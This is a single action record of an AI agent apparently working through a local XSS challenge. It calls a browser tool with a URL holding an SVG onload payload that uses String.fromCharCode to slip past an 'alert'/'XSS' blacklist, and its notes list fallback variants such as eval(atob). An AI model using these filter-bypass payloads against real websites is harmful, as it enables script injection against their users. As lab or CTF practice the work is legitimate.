# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s，页面出现含'XSS'弹窗即通过；若 fromCharCode 也被拦则改用 eval(atob)/top['alert'] 变体","directly_call_identifier":"test_alert_fromcharcode","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"ai-browser","timeout":30,"url":"http://127.0.0.1:32863/page?name=%3Csvg%20onload%3Dalert(String.fromCharCode(88%2C83%2C83))%3E"},"next_movements":[{"content":"绕过 alert 黑名单：改用 String.fromCharCode(88,83,83) 构造 'XSS' 字符串，浏览器验证执行","id":"test_payloads_browser","op":"doing"}]}
```

